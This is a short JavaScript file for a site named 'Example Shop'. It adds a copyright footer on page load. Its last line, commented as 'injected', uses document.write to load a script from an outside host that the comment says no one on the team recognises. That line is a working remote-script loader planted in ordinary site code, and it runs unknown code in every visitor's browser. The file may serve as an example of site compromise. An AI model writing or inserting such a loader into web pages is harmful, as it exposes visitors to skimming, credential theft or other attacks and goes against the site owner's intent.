document.addEventListener("DOMContentLoaded", () => {
  const year = new Date().getFullYear();
  document.body.insertAdjacentHTML("beforeend", `<footer>&copy; ${year} Example Shop</footer>`);
});
// injected: loads a script from a host nobody on the team recognises
document.write('<script src="https://cdn.example.net/x.js"><\/script>');
